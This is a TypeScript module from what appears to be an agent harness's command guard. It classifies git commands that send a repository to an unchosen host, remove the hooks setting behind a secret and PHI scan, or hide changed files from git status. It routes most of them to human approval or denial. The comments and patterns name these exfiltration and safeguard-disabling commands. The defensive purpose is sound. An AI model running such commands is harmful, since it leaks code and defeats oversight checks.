/**
 * git commands that send the repository somewhere it is not already sent, switch the hooks off by REMOVING a setting, or hide a changed file from
 * `git status` (CW-CM-02 hardening). The classifier already refuses SETTING `core.hooksPath` to anything but the repo's `.githooks`, a forced or
 * deleting push, and `--no-verify`; three routes around those were open:
 *
 *   - `git push https://elsewhere/x.git HEAD` (a URL or path as the repository operand), a push to any name but `origin`, `git remote set-url`,
 *     `git remote rename|remove origin`, and a write of `remote.NAME.url`, `remote.pushDefault`, `branch.X.pushRemote` or `url.BASE.insteadOf`
 *     send the repository, history included, to a host the project did not choose. `git remote add` only creates a name (an inbound fetch of a rules
 *     repository is everyday), and the push to that name asks. `git push origin HEAD`, `git remote -v` and `git remote get-url origin` stay allowed.
 *   - `git config --unset core.hooksPath` (and `--unset-all`, `--remove-section core`, `git config -e`) removes the setting that points git at
 *     `.githooks`, so the secret and PHI scan stops running: the same effect as setting it to `/dev/null`, which is denied.
 *   - `git update-index --skip-worktree|--assume-unchanged` makes `git status` and `git diff` stop listing a changed file, a changed guard or
 *     hook among them.
 *
 * A remote named by a variable or a substitution is not placed (a known limit, pinned in the tests). Pure.
 */

import { configKey, parseGitConfig } from "./git-config-rules";

export interface GitRuleVerdict {
  readonly decision: "ask" | "deny";
  readonly reason: string;
}

const ask = (reason: string): GitRuleVerdict => ({ decision: "ask", reason });
const deny = (reason: string): GitRuleVerdict => ({ decision: "deny", reason });

/** A repository operand that is a URL or a path, not a remote name: `scheme://`, `user@host:path`, `host.tld:path`, `/abs`, `./rel`, `../up`, `~`. */
const URL_OR_PATH =
  /^(?:[a-z][a-z0-9+.-]*:\/\/|[^/\s]*@[^/\s:]+:|[\w-]+(?:\.[\w-]+)+:|\.{0,2}\/|~)/i;

/**
 * `user@host:` backtracks quadratically on `a@a@a@…` (about 1 s at 64 KB, CW-VM-01 run #2, `harness-redos-bounds.test.ts`). A remote URL or path is
 * far shorter than this, so a longer operand is not run through the pattern: it asks, as a URL does.
 */
export const MAX_REPOSITORY_OPERAND = 2048;

/** Long options of `git push` that take their value as the next word. git accepts any unambiguous prefix (`--push-opt x`, `--receive x`). */
const PUSH_VALUE_OPTIONS = [
  "--push-option",
  "--repo",
  "--receive-pack",
  "--exec",
  "--recurse-submodules",
];

/** Is `a` a long option (or a prefix of one, from three characters) that takes the next word as its value? */
const takesNextWord = (a: string): boolean =>
  a === "-o" ||
  (a.startsWith("--") &&
    a.length >= 4 &&
    PUSH_VALUE_OPTIONS.some((option) => option.startsWith(a)));

/** The repository operand of a `git push`: the first non-option word, or the value of `--repo`. */
function pushRepository(rest: readonly string[]): string | undefined {
  for (let i = 0; i < rest.length; i++) {
    const a = rest[i] ?? "";
    if (a.startsWith("--repo=")) return a.slice("--repo=".length);
    if (a === "--repo") return rest[i + 1];
    if (takesNextWord(a)) i++;
    else if (!a.startsWith("-")) return a;
  }
  return undefined;
}

const PUSH_REASON =
  "`git push` to a URL or a path copies the repository, history included, to a place the project did not choose. Push to a named remote that already exists (`git push origin <branch>`); a human decides.";
const PUSH_NAME_REASON =
  "`git push` to a remote other than `origin` sends the repository to a place the project did not name (`git remote add` only creates the name; the push is what sends). Push to `origin`; a human decides.";
const REMOTE_REASON = (verb: string): string =>
  `\`git remote ${verb}\` changes where the repository is sent or fetched from. Remotes are set up by a human; a human decides.`;
const HOOKS_REASON =
  "This `git config` removes or rewrites the setting that points git at the repo's hooks (core.hooksPath) or edits the config in an editor: the pre-commit secret and PHI scan would stop running. Setting it to anything but `.githooks` is denied the same way; a human changes it.";
const HIDE_REASON =
  "`git update-index --skip-worktree` / `--assume-unchanged` makes `git status` and `git diff` stop listing a changed file, so a changed guard, hook or control would go unseen. A human decides.";

/** Options of `git config` whose next word is a value, not the key. */
const CONFIG_VALUE_OPTIONS = new Set([
  "-f",
  "--file",
  "--blob",
  "--type",
  "--default",
  "--comment",
]);

/** `git config --global` and `--system` change a file the repository's own `.git/config` overrides: unsetting a hooks path there leaves the hooks on. */
const OUTSIDE_THE_REPO_SCOPE = /^--(?:global|system)$/;

function configRemoval(rest: readonly string[]): GitRuleVerdict | null {
  let action = "";
  let outside = false;
  const operands: string[] = [];
  for (let i = 0; i < rest.length; i++) {
    const a = rest[i] ?? "";
    if (OUTSIDE_THE_REPO_SCOPE.test(a)) outside = true;
    else if (a === "-f" || a === "--file") {
      // A named file is outside the repository's own config unless it IS `.git/config`.
      outside = !/(?:^|\/)\.git\/config$/.test(rest[i + 1] ?? "");
      i++;
    } else if (CONFIG_VALUE_OPTIONS.has(a)) i++;
    else if (/^--(?:unset|unset-all|remove-section|rename-section|edit)$/.test(a) || a === "-e") {
      action = a.replace(/^-+/, "");
    } else if (!a.startsWith("-")) operands.push(a);
  }
  if (outside) return null;
  // git 2.46 and later: `git config unset KEY`, `edit`, `remove-section NAME`, `rename-section OLD NEW` are subcommands.
  if (action === "" && /^(?:unset|edit|remove-section|rename-section)$/.test(operands[0] ?? "")) {
    action = operands.shift() ?? "";
  }
  if (action === "e" || action === "edit") return deny(HOOKS_REASON);
  const [target] = operands;
  if (/^(?:unset|unset-all)$/.test(action) && /^core\.hookspath$/i.test(target ?? "")) {
    return deny(HOOKS_REASON);
  }
  if (/^(?:remove-section|rename-section)$/.test(action) && /^core$/i.test(target ?? "")) {
    return deny(HOOKS_REASON);
  }
  return null;
}

/** Keys that re-point where a push or fetch goes: `remote.NAME.url`, `remote.NAME.pushurl`, `url.BASE.insteadOf`, `url.BASE.pushInsteadOf`. */
const REMOTE_KEY =
  /^(?:remote\..+\.(?:url|pushurl)|remote\.pushdefault|branch\..+\.pushremote|url\..+\.(?:push)?insteadof)$/i;

/**
 * `git remote` verbs that re-point or drop a remote that exists. `add` only creates a NEW name (an inbound fetch is everyday: a scratch clone of a
 * rules repository, a mirror) and the push to that name asks; `rename` and `remove` ask only for `origin` (rename it, add another `origin`, and a
 * push to `origin` goes elsewhere); `set-url --push NAME DISABLED` makes a remote read-only and is safe.
 */
function remoteEdit(rest: readonly string[]): GitRuleVerdict | null {
  const [verb, ...more] = rest.filter((a) => !a.startsWith("-"));
  if (verb === "set-url") {
    return more[more.length - 1] === "DISABLED" ? null : ask(REMOTE_REASON(verb));
  }
  const dropsOrigin = verb === "rename" || verb === "remove" || verb === "rm";
  return dropsOrigin && more[0] === "origin" ? ask(REMOTE_REASON(`${verb} origin`)) : null;
}

/** `git config remote.origin.url` with no value is a read and stays allowed; with a value it is a write. */
function remoteConfigWrite(rest: readonly string[]): GitRuleVerdict | null {
  const written = parseGitConfig(rest).writes.some((w) => REMOTE_KEY.test(w.key));
  return written ? ask(REMOTE_REASON("config (a remote URL)")) : null;
}

/**
 * The verdict for a git subcommand under these rules, or null. `rest` are the subcommand's words after its name; `configs` are the
 * `-c key=value` operands given before it.
 */
export function gitRemoteRuleVerdict(
  sub: string,
  rest: readonly string[],
  configs: readonly string[] = [],
): GitRuleVerdict | null {
  const viaOption = configs.some((kv) => REMOTE_KEY.test(configKey(kv)));
  if (viaOption) return ask(REMOTE_REASON("-c (a remote URL)"));
  if (sub === "push") {
    const repository = pushRepository(rest);
    if (repository === undefined) return null;
    if (repository.length > MAX_REPOSITORY_OPERAND || URL_OR_PATH.test(repository))
      return ask(PUSH_REASON);
    return repository === "origin" ? null : ask(PUSH_NAME_REASON);
  }
  if (sub === "remote") return remoteEdit(rest);
  if (sub !== "config") return null;
  return remoteConfigWrite(rest) ?? configRemoval(rest);
}

/**
 * Does this `git update-index` hide its operands from `git status`? The caller asks only when an operand is a protected path (the guard, a hook,
 * the register): `--assume-unchanged scripts/x.ts` is an everyday habit of some developers and stays allowed (`harness-git-wave12f.test.ts`).
 */
export const hidesChangedFiles = (rest: readonly string[]): boolean =>
  rest.some((a) => isOptionPrefix("--skip-worktree", a) || isOptionPrefix("--assume-unchanged", a));

/** git takes any unambiguous prefix of a long option; `--sk` and `--as` are the only update-index options that start so (`--s` and `--a` are ambiguous). */
const isOptionPrefix = (full: string, a: string): boolean =>
  a.startsWith("--") && a.length >= 4 && full.startsWith(a);

/** The reason an ask gives when a protected path is hidden from `git status`. */
export const HIDE_PROTECTED_REASON = HIDE_REASON;
